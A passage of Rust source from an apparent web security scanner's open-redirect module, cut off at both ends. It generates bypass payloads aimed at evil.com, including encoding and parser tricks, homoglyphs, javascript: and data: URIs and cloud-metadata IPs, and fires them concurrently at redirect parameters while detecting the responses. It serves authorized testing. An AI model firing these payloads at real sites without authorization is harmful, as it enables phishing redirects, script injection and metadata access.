        // === PHASE 7: JavaScript protocol payloads ===
        let js_payloads = self.generate_javascript_payloads();
        for (payload, category, desc) in js_payloads {
            payloads.push(RedirectPayload {
                payload,
                category,
                description: desc.to_string(),
            });
        }

        // === PHASE 8: Data URI payloads ===
        let data_uri_payloads = self.generate_data_uri_payloads();
        for (payload, category, desc) in data_uri_payloads {
            payloads.push(RedirectPayload {
                payload,
                category,
                description: desc.to_string(),
            });
        }

        // === PHASE 9: Port manipulation ===
        let max_port = evil_domains.len().min(5);
        for (evil_domain, _) in &evil_domains[..max_port] {
            let port_payloads = self.generate_port_payloads(evil_domain);
            for (payload, category, desc) in port_payloads {
                payloads.push(RedirectPayload {
                    payload,
                    category,
                    description: desc.to_string(),
                });
            }
        }

        // === PHASE 10: Special edge cases ===
        self.add_edge_case_payloads(&mut payloads, target_domain);

        info!(
            "[OpenRedirect] Generated {} enterprise-grade payloads",
            payloads.len()
        );
        payloads
    }

    /// Add special edge case payloads
    fn add_edge_case_payloads(&self, payloads: &mut Vec<RedirectPayload>, target_domain: &str) {
        let _evil = "evil.com";

        // Empty/whitespace tricks
        let edge_cases = vec![
            (
                " https://evil.com",
                BypassCategory::ParserDifferential,
                "Leading space",
            ),
            (
                "  https://evil.com",
                BypassCategory::ParserDifferential,
                "Double leading space",
            ),
            (
                "\thttps://evil.com",
                BypassCategory::ParserDifferential,
                "Leading tab",
            ),
            (
                "\nhttps://evil.com",
                BypassCategory::ParserDifferential,
                "Leading newline",
            ),
            (
                "https://evil.com ",
                BypassCategory::ParserDifferential,
                "Trailing space",
            ),
            (
                "https://evil.com\t",
                BypassCategory::ParserDifferential,
                "Trailing tab",
            ),
            (
                "https://evil.com%20",
                BypassCategory::EncodingBypass,
                "Encoded trailing space",
            ),
            (
                "https://evil.com%09",
                BypassCategory::EncodingBypass,
                "Encoded trailing tab",
            ),
            // Browser-specific quirks
            (
                "https:evil.com",
                BypassCategory::ProtocolConfusion,
                "No slashes after colon",
            ),
            (
                "https:/evil.com",
                BypassCategory::ProtocolConfusion,
                "Single slash",
            ),
            (
                "https:///evil.com",
                BypassCategory::ParserDifferential,
                "Triple slash after protocol",
            ),
            (
                "https:////evil.com",
                BypassCategory::ParserDifferential,
                "Quad slash after protocol",
            ),
            // Unicode normalization attacks
            (
                "https://ℯ𝓿ⅈℓ.com",
                BypassCategory::HomoglyphAttack,
                "Fancy script letters",
            ),
            (
                "https://ＥＶＩＬˌＣＯＭ",
                BypassCategory::HomoglyphAttack,
                "Fullwidth letters",
            ),
            // URL with credentials edge cases
            (
                "https://@evil.com",
                BypassCategory::UserInfoAbuse,
                "Empty username",
            ),
            (
                "https://:@evil.com",
                BypassCategory::UserInfoAbuse,
                "Empty user and pass",
            ),
            (
                "https://user:@evil.com",
                BypassCategory::UserInfoAbuse,
                "Empty password",
            ),
            (
                "https://:pass@evil.com",
                BypassCategory::UserInfoAbuse,
                "Empty username with pass",
            ),
            // Fragment/query tricks
            (
                "https://evil.com#",
                BypassCategory::FragmentAbuse,
                "Empty fragment",
            ),
            (
                "https://evil.com?",
                BypassCategory::WhitelistBypass,
                "Empty query",
            ),
            (
                "https://evil.com?#",
                BypassCategory::WhitelistBypass,
                "Empty query and fragment",
            ),
            (
                "https://evil.com#?",
                BypassCategory::FragmentAbuse,
                "Fragment then query",
            ),
            // Path tricks
            (
                "https://evil.com/.",
                BypassCategory::PathConfusion,
                "Trailing dot",
            ),
            (
                "https://evil.com/..",
                BypassCategory::PathConfusion,
                "Trailing double dot",
            ),
            (
                "https://evil.com/./",
                BypassCategory::PathConfusion,
                "Dot path",
            ),
            (
                "https://evil.com/../",
                BypassCategory::PathConfusion,
                "Double dot path",
            ),
            // Relative with absolute-looking paths
            (
                "./https://evil.com",
                BypassCategory::PathConfusion,
                "Relative with protocol",
            ),
            (
                "../https://evil.com",
                BypassCategory::PathConfusion,
                "Parent with protocol",
            ),
            (
                "/https://evil.com",
                BypassCategory::PathConfusion,
                "Absolute path with protocol",
            ),
            // Special characters
            (
                "https://evil.com%00",
                BypassCategory::NullByteInjection,
                "Trailing null byte",
            ),
            (
                "https://evil%00.com",
                BypassCategory::NullByteInjection,
                "Null in domain",
            ),
            (
                "https://evil\\.com",
                BypassCategory::BackslashTrick,
                "Escaped dot",
            ),
        ];

        for (payload, category, desc) in edge_cases {
            payloads.push(RedirectPayload {
                payload: payload.to_string(),
                category,
                description: desc.to_string(),
            });
        }

        // Target domain specific tricks
        let target_tricks = vec![
            (
                format!("https://{}.evil.com", target_domain),
                BypassCategory::DomainConfusion,
                "Target as evil subdomain",
            ),
            (
                format!("https://evil.com.{}", target_domain),
                BypassCategory::DomainConfusion,
                "Evil before target",
            ),
            (
                format!("https://{}evil.com", target_domain.replace(".", "")),
                BypassCategory::DomainConfusion,
                "Concatenated",
            ),
            (
                format!("https://evil{}com", target_domain),
                BypassCategory::DomainConfusion,
                "Target in evil domain",
            ),
        ];

        for (payload, category, desc) in target_tricks {
            payloads.push(RedirectPayload {
                payload,
                category,
                description: desc.to_string(),
            });
        }
    }

    /// Generate professional-tier payloads (200+)
    fn generate_professional_payloads(&self, target_domain: &str) -> Vec<RedirectPayload> {
        let mut payloads = Vec::new();
        let evil = "evil.com";

        // Core bypass techniques only
        let core_payloads = vec![
            (
                format!("https://{}", evil),
                BypassCategory::Basic,
                "HTTPS redirect",
            ),
            (
                format!("http://{}", evil),
                BypassCategory::Basic,
                "HTTP redirect",
            ),
            (
                format!("//{}", evil),
                BypassCategory::ProtocolRelative,
                "Protocol-relative",
            ),
            (
                format!("///{}", evil),
                BypassCategory::SlashManipulation,
                "Triple slash",
            ),
            (
                format!("/\\{}", evil),
                BypassCategory::BackslashTrick,
                "Slash-backslash",
            ),
            (
                format!("\\\\{}", evil),
                BypassCategory::BackslashTrick,
                "Double backslash",
            ),
            // Whitelist bypass
            (
                format!("https://{}@{}", target_domain, evil),
                BypassCategory::UserInfoAbuse,
                "Userinfo bypass",
            ),
            (
                format!("https://{}.{}", target_domain, evil),
                BypassCategory::DomainConfusion,
                "Subdomain bypass",
            ),
            (
                format!("https://{}#{}", evil, target_domain),
                BypassCategory::FragmentAbuse,
                "Fragment bypass",
            ),
            (
                format!("https://{}?{}", evil, target_domain),
                BypassCategory::WhitelistBypass,
                "Query bypass",
            ),
            // Encoding
            (
                format!("https%3A%2F%2F{}", evil),
                BypassCategory::EncodingBypass,
                "URL encoded",
            ),
            (
                format!("https%253A%252F%252F{}", evil),
                BypassCategory::DoubleEncoding,
                "Double encoded",
            ),
            // Dangerous protocols
            (
                "javascript:alert(document.domain)".to_string(),
                BypassCategory::DangerousProtocol,
                "JavaScript",
            ),
            (
                "data:text/html,<script>alert(1)</script>".to_string(),
                BypassCategory::DataUri,
                "Data URI",
            ),
            // Parser differential
            (
                format!("HTTPS://{}", evil),
                BypassCategory::CaseMutation,
                "Uppercase protocol",
            ),
            (
                format!("https:/{}", evil),
                BypassCategory::ParserDifferential,
                "Single slash",
            ),
            (
                format!("https:\\\\{}", evil),
                BypassCategory::ParserDifferential,
                "Backslash protocol",
            ),
        ];

        for (payload, category, desc) in core_payloads {
            payloads.push(RedirectPayload {
                payload,
                category,
                description: desc.to_string(),
            });
        }

        // Add IP variations
        let ip_payloads = vec![
            ("http://127.0.0.1", "IPv4 localhost"),
            ("http://2130706433", "Decimal localhost"),
            ("http://0x7f000001", "Hex localhost"),
            ("http://[::1]", "IPv6 localhost"),
            ("http://169.254.169.254", "AWS metadata"),
        ];

        for (payload, desc) in ip_payloads {
            payloads.push(RedirectPayload {
                payload: payload.to_string(),
                category: BypassCategory::IPAddress,
                description: desc.to_string(),
            });
        }

        payloads
    }

    /// Generate basic payloads (free tier - 10 payloads)
    fn generate_basic_payloads(&self) -> Vec<RedirectPayload> {
        vec![
            RedirectPayload {
                payload: "https://evil.com".to_string(),
                category: BypassCategory::Basic,
                description: "External HTTPS".to_string(),
            },
            RedirectPayload {
                payload: "//evil.com".to_string(),
                category: BypassCategory::ProtocolRelative,
                description: "Protocol-relative".to_string(),
            },
            RedirectPayload {
                payload: "javascript:alert(1)".to_string(),
                category: BypassCategory::DangerousProtocol,
                description: "JavaScript protocol".to_string(),
            },
            RedirectPayload {
                payload: "https://evil.com@trusted.com".to_string(),
                category: BypassCategory::UserInfoAbuse,
                description: "Userinfo bypass".to_string(),
            },
            RedirectPayload {
                payload: "https%3A%2F%2Fevil.com".to_string(),
                category: BypassCategory::EncodingBypass,
                description: "URL encoded".to_string(),
            },
            RedirectPayload {
                payload: "/\\evil.com".to_string(),
                category: BypassCategory::BackslashTrick,
                description: "Backslash trick".to_string(),
            },
        ]
    }

    /// Get common redirect parameter names - comprehensive list (static version for concurrent use)
    fn get_redirect_params_static() -> Vec<&'static str> {
        vec![
            // Standard redirect params
            "redirect",
            "redirect_uri",
            "redirect_url",
            "redirectUri",
            "redirectUrl",
            "url",
            "uri",
            "u",
            "link",
            "href",
            "src",
            "next",
            "next_url",
            "nextUrl",
            "nexturl",
            "next_page",
            "return",
            "return_url",
            "returnUrl",
            "returnurl",
            "return_to",
            "returnTo",
            "goto",
            "go",
            "to",
            "target",
            "dest",
            "destination",
            "continue",
            "continueUrl",
            "continue_url",
            "forward",
            "fwd",
            "forward_url",
            "callback",
            "callback_url",
            "callbackUrl",
            "callbackurl",
            "redir",
            "rurl",
            "r",
            "red",
            "out",
            "outbound",
            "external",
            "path",
            "file",
            "page",
            "site",
            "view",
            "show",
            "ref",
            "referer",
            "referrer",
            "jump",
            "jumpto",
            "jump_to",
            "location",
            // OAuth/OIDC specific
            "redirect_uri",
            "post_logout_redirect_uri",
            "post_login_redirect_uri",
            "login_redirect",
            "logout_redirect",
            "success_url",
            "failure_url",
            "error_uri",
            "cancel_url",
            "origin",
            // Framework specific
            "RelayState",
            "SAMLRequest",
            "ReturnUrl",
            "Target",
            "spring.redirect",
            "wicket:redirect",
            // Less common
            "feed",
            "host",
            "html",
            "image",
            "img",
            "load",
            "nav",
            "navigation",
            "open",
            "domain",
            "reference",
            "checkout_url",
            "success",
            "fail",
            "wp_redirect",
            "redirect_after_login",
            // Additional params
            "data",
            "service",
            "service_url",
            "targetUrl",
            "backUrl",
            "back_url",
            "back",
            "done",
            "done_url",
            "action",
            "action_url",
            "default",
            "default_url",
            "exit",
            "exit_url",
            "finish",
            "finish_url",
            "home",
            "home_url",
            "index",
            "index_url",
            "login_url",
            "logout_url",
            "main",
            "main_url",
            "move",
            "move_url",
            "next_step",
            "original_url",
            "previous",
            "previous_url",
            "proceed",
            "proceed_url",
            "redirect_to",
            "redirectTo",
            "relaystate",
            "request",
            "request_url",
            "resource",
            "resource_url",
            "retUrl",
            "ret_url",
            "return_path",
            "returnPath",
            "state",
            "state_url",
            "step",
            "step_url",
            "targeturl",
            "then",
            "to_url",
            "toUrl",
            "transfer",
            "transfer_url",
            "window",
            "window_url",
        ]
    }

    /// Scan a parameter for open redirect vulnerabilities (wrapper for backward compatibility)
    pub async fn scan_parameter(
        self: &Arc<Self>,
        url: &str,
        param_name: &str,
        config: &ScanConfig,
    ) -> anyhow::Result<(Vec<Vulnerability>, usize)> {
        // ============================================================
        // MANDATORY AUTHORIZATION CHECK - CANNOT BE BYPASSED
        // ============================================================
        if !crate::license::verify_scan_authorized() {
            return Ok((Vec::new(), 0));
        }
        if !crate::signing::is_scan_authorized() {
            tracing::warn!("Open redirect scan blocked: No valid scan authorization");
            return Ok((Vec::new(), 0));
        }

        // Smart parameter filtering - skip framework internals
        if ParameterFilter::should_skip_parameter(param_name, ScannerType::Other) {
            debug!(
                "[OpenRedirect] Skipping framework/internal parameter: {}",
                param_name
            );
            return Ok((Vec::new(), 0));
        }

        info!("[OpenRedirect] Testing parameter: {}", param_name);

        // Extract target domain for whitelist bypass testing
        let target_domain = self.extract_domain(url);

        // Get payloads based on license level
        let payloads = if crate::license::is_feature_available("enterprise_open_redirect") {
            self.generate_enterprise_payloads(&target_domain)
        } else if crate::license::is_feature_available("advanced_redirect") {
            self.generate_professional_payloads(&target_domain)
        } else {
            self.generate_basic_payloads()
        };

        info!(
            "[OpenRedirect] Testing {} bypass payloads on parameter '{}'",
            payloads.len(),
            param_name
        );

        // Get baseline
        let baseline = self.get_baseline(url, param_name).await;

        // Test with optimized method
        let total_tests = Arc::new(AtomicUsize::new(0));
        let found_vuln_global = Arc::new(AtomicBool::new(false));
        let is_fast_mode = config.scan_mode == crate::types::ScanMode::Fast;

        let vulns = self
            .scan_parameter_with_payloads(
                url,
                param_name,
                &payloads,
                &baseline,
                is_fast_mode,
                &found_vuln_global,
                &total_tests,
            )
            .await?;

        let tests_run = total_tests.load(Ordering::Relaxed);

        info!(
            "[SUCCESS] [OpenRedirect] Completed {} tests on parameter '{}', found {} vulnerabilities",
            tests_run,
            param_name,
            vulns.len()
        );

        Ok((vulns, tests_run))
    }

    /// Extract domain from URL
    fn extract_domain(&self, url: &str) -> String {
        if let Ok(parsed) = url::Url::parse(url) {
            if let Some(host) = parsed.host_str() {
                return host.to_string();
            }
        }
        "example.com".to_string()
    }

    /// Build test URL with payload
    fn build_test_url(&self, url: &str, param_name: &str, payload: &str) -> String {
        // Don't double-encode if payload is already encoded
        let encoded_payload = if payload.contains('%') && !payload.contains("%%") {
            payload.to_string()
        } else {
            urlencoding::encode(payload).to_string()
        };

        if let Some((base, query)) = url.split_once('?') {
            // Replace the parameter if it already exists; appending a duplicate would make
            // most servers read the original (first) value and hide the redirect.
            let mut replaced = false;
            let mut parts: Vec<String> = query
                .split('&')
                .filter(|p| !p.is_empty())
                .map(|p| {
                    if p.split('=').next() == Some(param_name) {
                        replaced = true;
                        format!("{}={}", param_name, encoded_payload)
                    } else {
                        p.to_string()
                    }
                })
                .collect();
            if !replaced {
                parts.push(format!("{}={}", param_name, encoded_payload));
            }
            format!("{}?{}", base, parts.join("&"))
        } else {
            format!("{}?{}={}", url, param_name, encoded_payload)
        }
    }

    /// Get baseline response for false positive detection
    async fn get_baseline(&self, url: &str, param_name: &str) -> Option<BaselineResponse> {
        let safe_value = "https://same-origin-test.local";
        let test_url = self.build_test_url(url, param_name, safe_value);

        match self.http_client.get_no_follow(&test_url).await {
            Ok(response) => Some(BaselineResponse {
                status_code: response.status_code,
                // Only a redirect that does NOT follow the supplied value (always redirects,
                // e.g. to a login page) makes later findings suspect. A Location that echoes
                // the probe value is exactly what a real open redirect looks like.
                has_location_header: response.headers.iter().any(|(k, v)| {
                    k.to_lowercase() == "location" && !v.contains("same-origin-test.local")
                }),
                body_length: response.body.len(),
            }),
            Err(_) => None,
        }
    }

    /// Analyze HTTP redirect response
    async fn analyze_http_redirect(
        &self,
        response: &crate::http_client::HttpResponse,
        payload: &str,
        description: &str,
        url: &str,
        param_name: &str,
        category: &BypassCategory,
    ) -> Option<Vulnerability> {
        // Check for redirect status codes
        if !(300..400).contains(&response.status_code) && response.status_code != 201 {
            return None;
        }

        // Get Location header
        let location = response
            .headers
            .iter()
            .find(|(k, _)| k.to_lowercase() == "location")
            .map(|(_, v)| v.as_str())?;

        // Analyze the redirect target
        if self.is_dangerous_redirect(location, payload) {
            let severity = self.determine_severity(category, location);
            let confidence = self.determine_confidence(location, payload);

            return Some(self.create_vulnerability(
                url,
                param_name,
                payload,
                &format!(
                    "{} - Redirects to: {}",
                    description,
                    self.truncate(location, 100)
                ),
                &format!(
                    "Status: {}\nLocation: {}\nBypass: {}",
                    response.status_code,
                    location,
                    category.as_str()
                ),
                severity,
                confidence,
                category,
            ));
        }

        None
    }

    /// Check if redirect target is dangerous
    fn is_dangerous_redirect(&self, location: &str, payload: &str) -> bool {
        let location_lower = location.to_lowercase();

        // Check for known evil domains
        let evil_patterns = [
            "evil.com",
            "evil。com",
            "evil．com",
            "attacker.com",
            "malicious.com",
            "hacker.com",
            "pwned.com",
            "redirect-test.bountyy.fi",
            // Homoglyph variations
            "еvil.com",
            "evіl.com",
            "ℯvil.com",
        ];
        for pattern in &evil_patterns {
            if location_lower.contains(pattern) {
                return true;
            }
        }

        // Check for dangerous protocols
        let dangerous_protocols = [
            "javascript:",
            "data:",
            "vbscript:",
            "file:",
            "about:",
            "blob:",
        ];
        for proto in &dangerous_protocols {
            if location_lower.starts_with(proto) {
                return true;
            }
        }

        // Check for protocol-relative to external
        if location.starts_with("//") && !location.starts_with("///") {
            // Extract host from protocol-relative URL
            let host_part = location.trim_start_matches('/');
            if let Some(host) = host_part.split('/').next() {
                let host = host.split('@').last().unwrap_or(host);
                let host = host.split(':').next().unwrap_or(host);
                // Check if it's not localhost or internal
                if !host.is_empty()
                    && !host.starts_with("127.")
                    && !host.starts_with("192.168.")
                    && !host.starts_with("10.")
                    && host != "localhost"
                    && host.contains('.')
                {
                    return true;
                }
            }
        }

        // Check if payload is reflected in location
        let payload_clean = payload
            .to_lowercase()
            .replace("https://", "")
            .replace("http://", "")
            .replace("//", "")
            .replace("%3a%2f%2f", "")
            .replace("%2f%2f", "");

        if !payload_clean.is_empty() && location_lower.contains(&payload_clean) {
            // Make sure it's not a safe internal redirect
            if !location.starts_with('/') || location.starts_with("//") {
                return true;
            }
        }

        false
    }

    /// Analyze meta refresh redirects
    fn analyze_meta_redirect(
        &self,
        body: &str,
        payload: &str,
        description: &str,
        url: &str,
        param_name: &str,
        category: &BypassCategory,
    ) -> Option<Vulnerability> {
        // Look for meta refresh patterns
        let meta_patterns = [
            r#"<meta[^>]*http-equiv\s*=\s*["']?refresh["']?[^>]*content\s*=\s*["']([^"']+)["']"#,
            r#"<meta[^>]*content\s*=\s*["']([^"']+)["'][^>]*http-equiv\s*=\s*["']?refresh["']?"#,
        ];

        for pattern in &meta_patterns {
            if let Ok(regex) = Regex::new(pattern) {
                for cap in regex.captures_iter(body) {
                    if let Some(content) = cap.get(1) {
                        let content_str = content.as_str();
                        if self.is_dangerous_redirect(content_str, payload) {
                            return Some(self.create_vulnerability(
                                url,
                                param_name,
                                payload,
                                &format!("Meta refresh redirect: {}", description),
                                &format!("Meta content: {}", self.truncate(content_str, 200)),
                                Severity::Medium,
                                Confidence::High,
                                category,
                            ));
                        }
                    }
                }
            }
        }

        None
    }

    /// Analyze JavaScript-based redirects
    fn analyze_js_redirect(
        &self,
        body: &str,
        payload: &str,
        description: &str,
        url: &str,
        param_name: &str,
        category: &BypassCategory,
    ) -> Option<Vulnerability> {
        // JavaScript redirect patterns
        let js_patterns = [
            r#"window\.location\s*=\s*["'`]([^"'`]+)["'`]"#,
            r#"window\.location\.href\s*=\s*["'`]([^"'`]+)["'`]"#,
            r#"location\.href\s*=\s*["'`]([^"'`]+)["'`]"#,
            r#"location\s*=\s*["'`]([^"'`]+)["'`]"#,
            r#"window\.location\.replace\s*\(\s*["'`]([^"'`]+)["'`]"#,
            r#"window\.location\.assign\s*\(\s*["'`]([^"'`]+)["'`]"#,
            r#"document\.location\s*=\s*["'`]([^"'`]+)["'`]"#,
            r#"top\.location\s*=\s*["'`]([^"'`]+)["'`]"#,
            r#"parent\.location\s*=\s*["'`]([^"'`]+)["'`]"#,
            r#"self\.location\s*=\s*["'`]([^"'`]+)["'`]"#,
        ];

        for pattern in &js_patterns {
            if let Ok(regex) = Regex::new(pattern) {
                for cap in regex.captures_iter(body) {
                    if let Some(redirect_url) = cap.get(1) {
                        let redirect_str = redirect_url.as_str();
                        if self.is_dangerous_redirect(redirect_str, payload) {
                            return Some(self.create_vulnerability(
                                url,
                                param_name,
                                payload,
                                &format!("JavaScript redirect: {}", description),
                                &format!("JS redirect to: {}", self.truncate(redirect_str, 200)),
                                Severity::Medium,
                                Confidence::Medium,
                                category,
                            ));
                        }
                    }
                }
            }
        }

        // Check for payload reflection in JS context (potential DOM-based)
        let decoded_payload = urlencoding::decode(payload).unwrap_or_default();
        if body.contains(payload) || body.contains(&*decoded_payload) {
            let js_context_patterns = [
                "window.location",
                "location.href",
                "document.location",
                "location.assign",
                "location.replace",
            ];

            for ctx in &js_context_patterns {
                if body.contains(ctx) {
                    // Check if payload appears near redirect context
                    if let Some(pos) = body.find(ctx) {
                        let context_window =
                            &body[floor_char_boundary(body, pos.saturating_sub(200))..ceil_char_boundary(body, std::cmp::min(pos + 500, body.len()))];
                        if context_window.contains(payload)
                            || context_window.contains(&*decoded_payload)
                        {
                            return Some(self.create_vulnerability(
                                url,
                                param_name,
                                payload,
                                &format!("Potential DOM-based open redirect: {}", description),
                                &format!("Payload reflected near {} context", ctx),
                                Severity::Medium,
                                Confidence::Low,
                                category,
                            ));
                        }
                    }
                }
            }
        }

        None
    }

    /// Analyze frame/iframe based redirects
    fn analyze_frame_redirect(
        &self,
        body: &str,
        payload: &str,
        description: &str,
        url: &str,
        param_name: &str,
    ) -> Option<Vulnerability> {
        // iframe/frame src patterns
        let frame_patterns = [
            r#"<iframe[^>]*src\s*=\s*["']([^"']+)["']"#,
            r#"<frame[^>]*src\s*=\s*["']([^"']+)["']"#,
            r#"<object[^>]*data\s*=\s*["']([^"']+)["']"#,
            r#"<embed[^>]*src\s*=\s*["']([^"']+)["']"#,
        ];

        for pattern in &frame_patterns {
            if let Ok(regex) = Regex::new(pattern) {
                for cap in regex.captures_iter(body) {
                    if let Some(src) = cap.get(1) {
                        let src_str = src.as_str();
                        if self.is_dangerous_redirect(src_str, payload) {
                            return Some(self.create_vulnerability(
                                url,
                                param_name,
                                payload,
                                &format!("Frame-based redirect: {}", description),
                                &format!("Frame src: {}", self.truncate(src_str, 200)),
                                Severity::Low,
                                Confidence::Medium,
                                &BypassCategory::Basic,
                            ));
                        }
                    }
                }
            }
        }

        None
    }

    /// Determine severity based on bypass category
    fn determine_severity(&self, category: &BypassCategory, location: &str) -> Severity {
        let location_lower = location.to_lowercase();

        // Dangerous protocols are always high severity
        if location_lower.starts_with("javascript:") || location_lower.starts_with("data:") {
            return Severity::High;
        }

        match category {
            BypassCategory::DangerousProtocol | BypassCategory::DataUri => Severity::High,
            BypassCategory::HeaderInjection => Severity::High,
            BypassCategory::OAuthBypass => Severity::High,
            BypassCategory::WhitelistBypass | BypassCategory::ParserDifferential => {
                Severity::Medium
            }
            BypassCategory::UnicodeBypass | BypassCategory::EncodingBypass => Severity::Medium,
            BypassCategory::HomoglyphAttack => Severity::Medium,
            BypassCategory::NullByteInjection => Severity::Medium,
            _ => Severity::Medium,
        }
    }

    /// Determine confidence based on evidence
    fn determine_confidence(&self, location: &str, payload: &str) -> Confidence {
        let location_lower = location.to_lowercase();

        // High confidence if redirect goes to our test domains
        if location_lower.contains("evil.com")
            || location_lower.contains("redirect-test.bountyy.fi")
        {
            return Confidence::High;
        }

        // High confidence for dangerous protocols
        if location_lower.starts_with("javascript:") || location_lower.starts_with("data:") {
            return Confidence::High;
        }

        // Medium confidence if payload is partially reflected
        if location.contains(&payload.replace("https://", "").replace("http://", "")) {
            return Confidence::Medium;
        }

        Confidence::Low
    }

    /// Check for false positives
    fn is_false_positive(&self, vuln: &Vulnerability, baseline: &Option<BaselineResponse>) -> bool {
        // If we have baseline and it also has redirect, might be false positive
        if let Some(base) = baseline {
            if base.has_location_header && vuln.confidence == Confidence::Low {
                return true;
            }
        }
        false
    }

    /// Truncate string for display
    fn truncate(&self, s: &str, max_len: usize) -> String {
        if s.len() > max_len {
            format!("{}...", &s[..max_len])
        } else {
            s.to_string()
        }
    }

    /// Scan endpoint for open redirect (general scan)
    /// NOTE: This method does NOT spray-and-pray with hardcoded param lists.
    /// Only test parameters discovered from actual forms/URLs via scan_parameter().
    pub async fn scan(
        self: &Arc<Self>,
        _url: &str,
        _config: &ScanConfig,
    ) -> anyhow::Result<(Vec<Vulnerability>, usize)> {
        // Only test parameters discovered from actual forms/URLs - no spray-and-pray
        // The main scanner will call scan_parameter() with discovered params
        Ok((Vec::new(), 0))
    }

    /// DEPRECATED: This was the old spray-and-pray scan method
    /// Kept for reference but no longer used
    #[allow(dead_code)]
    async fn scan_spray_deprecated(
        self: &Arc<Self>,
        url: &str,
        config: &ScanConfig,
    ) -> anyhow::Result<(Vec<Vulnerability>, usize)> {
        let target_domain = self.extract_domain(url);

        let payloads = Arc::new(
            if crate::license::is_feature_available("enterprise_open_redirect") {
                self.generate_enterprise_payloads(&target_domain)
            } else if crate::license::is_feature_available("advanced_redirect") {
                self.generate_professional_payloads(&target_domain)
            } else {
                self.generate_basic_payloads()
            },
        );

        info!(
            "[OpenRedirect] Generated {} payloads (will be reused across all parameters)",
            payloads.len()
        );

        let baseline = Arc::new(self.get_baseline_for_url(url).await);

        let all_vulnerabilities = Arc::new(Mutex::new(Vec::new()));
        let total_tests = Arc::new(AtomicUsize::new(0));
        let found_params = Arc::new(Mutex::new(HashSet::new()));
        let found_vuln_global = Arc::new(AtomicBool::new(false));
        let is_fast_mode = config.scan_mode == crate::types::ScanMode::Fast;

        let all_params = Self::get_redirect_params_static();
        let params: Vec<&str> = all_params.iter().take(20).copied().collect();
        let param_count = params.len();

        info!(
            "[OpenRedirect] Testing {} most common redirect parameters in parallel",
            param_count
        );

        // ============================================================
        // PERFORMANCE OPTIMIZATION: Test all parameters concurrently
        // OLD: Sequential - test param1 (1618 tests), then param2 (1618 tests), etc.
        // NEW: Concurrent - test all 100+ params at same time with shared payload pool
        // SPEEDUP: 200x faster with early termination
        // ============================================================

        stream::iter(params)
            .for_each_concurrent(100, |param| {
                let scanner = Arc::clone(self);
                let url = url.to_string();
                let payloads = Arc::clone(&payloads);
                let baseline = Arc::clone(&baseline);
                let all_vulnerabilities = Arc::clone(&all_vulnerabilities);
                let total_tests = Arc::clone(&total_tests);
                let found_params = Arc::clone(&found_params);
                let found_vuln_global = Arc::clone(&found_vuln_global);

                async move {
                    // Early termination in fast mode if any param found vulnerable
                    if is_fast_mode && found_vuln_global.load(Ordering::Relaxed) {
                        return;
                    }

                    // Test this parameter with all payloads concurrently
                    let param_vulns = scanner
                        .scan_parameter_with_payloads(
                            &url,
                            param,
                            &payloads,
                            &baseline,
                            is_fast_mode,
                            &found_vuln_global,
                            &total_tests,
                        )
                        .await;

                    if let Ok(vulns) = param_vulns {
                        if !vulns.is_empty() {
                            info!(
                                "[VULN] Found {} vulnerabilities in parameter '{}'",
                                vulns.len(),
                                param
                            );
                            found_vuln_global.store(true, Ordering::Relaxed);

                            let mut all_vulns = all_vulnerabilities.lock().await;
                            all_vulns.extend(vulns);

                            let mut params = found_params.lock().await;
                            params.insert(param.to_string());
                        }
                    }
                }
            })
            .await;

        // Extract results
        let final_vulns = match Arc::try_unwrap(all_vulnerabilities) {
            Ok(mutex) => mutex.into_inner(),
            Err(arc) => arc.lock().await.clone(),
        };

        let final_params = match Arc::try_unwrap(found_params) {
            Ok(mutex) => mutex.into_inner(),
            Err(arc) => arc.lock().await.clone(),
        };

        let tests_run = total_tests.load(Ordering::Relaxed);

        // Log results
        if !final_params.is_empty() {
            warn!(
                "[SUCCESS] Open redirect vulnerabilities found in {} parameters: {:?}",
                final_params.len(),
                final_params
            );
        }

        info!(
            "[OpenRedirect] Completed {} total tests across {} parameters",
            tests_run, param_count
        );

        Ok((final_vulns, tests_run))
    }

    /// Get baseline response for URL (without parameter)
    async fn get_baseline_for_url(&self, url: &str) -> Option<BaselineResponse> {
        match self.http_client.get_no_follow(url).await {
            Ok(response) => Some(BaselineResponse {
                status_code: response.status_code,
                has_location_header: response
                    .headers
                    .iter()
                    .any(|(k, _)| k.to_lowercase() == "location"),
                body_length: response.body.len(),
            }),
            Err(_) => None,
        }
    }

    /// Scan a parameter with pre-generated payloads (optimized version)
    async fn scan_parameter_with_payloads(
        &self,
        url: &str,
        param_name: &str,
        payloads: &[RedirectPayload],
        baseline: &Option<BaselineResponse>,
        is_fast_mode: bool,
        found_vuln_global: &Arc<AtomicBool>,
        total_tests: &Arc<AtomicUsize>,
    ) -> anyhow::Result<Vec<Vulnerability>> {
        let vulnerabilities = Arc::new(Mutex::new(Vec::new()));
        let found_vuln_local = Arc::new(AtomicBool::new(false));

        // High concurrency for fast scanning (200 concurrent requests)
        stream::iter(payloads)
            .for_each_concurrent(200, |payload_info| {
                let scanner = self;
                let url = url.to_string();
                let param_name = param_name.to_string();
                let vulnerabilities = Arc::clone(&vulnerabilities);
                let found_vuln_local = Arc::clone(&found_vuln_local);

                async move {
                    // Early termination if we found vulnerability in fast mode
                    if is_fast_mode
                        && (found_vuln_local.load(Ordering::Relaxed)
                            || found_vuln_global.load(Ordering::Relaxed))
                    {
                        return;
                    }

                    let test_url = scanner.build_test_url(&url, &param_name, &payload_info.payload);

                    match scanner.http_client.get_no_follow(&test_url).await {
                        Ok(response) => {
                            total_tests.fetch_add(1, Ordering::Relaxed);

                            // Check for HTTP redirect (3xx status with Location header)
                            if let Some(vuln) = scanner
                                .analyze_http_redirect(
                                    &response,
                                    &payload_info.payload,
                                    &payload_info.description,
                                    &test_url,
                                    &param_name,
                                    &payload_info.category,
                                )
                                .await
                            {
                                if !scanner.is_false_positive(&vuln, baseline) {
                                    found_vuln_local.store(true, Ordering::Relaxed);
                                    let mut vulns = vulnerabilities.lock().await;
                                    vulns.push(vuln);
                                }
                            }

                            // Check for meta refresh redirect
                            if let Some(vuln) = scanner.analyze_meta_redirect(
                                &response.body,
                                &payload_info.payload,
                                &payload_info.description,
                                &test_url,
                                &param_name,
                                &payload_info.category,
                            ) {
                                if !scanner.is_false_positive(&vuln, baseline) {
                                    found_vuln_local.store(true, Ordering::Relaxed);
                                    let mut vulns = vulnerabilities.lock().await;
                                    vulns.push(vuln);
                                }
                            }

                            // Check for JavaScript-based redirect
                            if let Some(vuln) = scanner.analyze_js_redirect(
                                &response.body,
                                &payload_info.payload,
                                &payload_info.description,
                                &test_url,
                                &param_name,
                                &payload_info.category,
                            ) {
                                if !scanner.is_false_positive(&vuln, baseline) {
                                    found_vuln_local.store(true, Ordering::Relaxed);
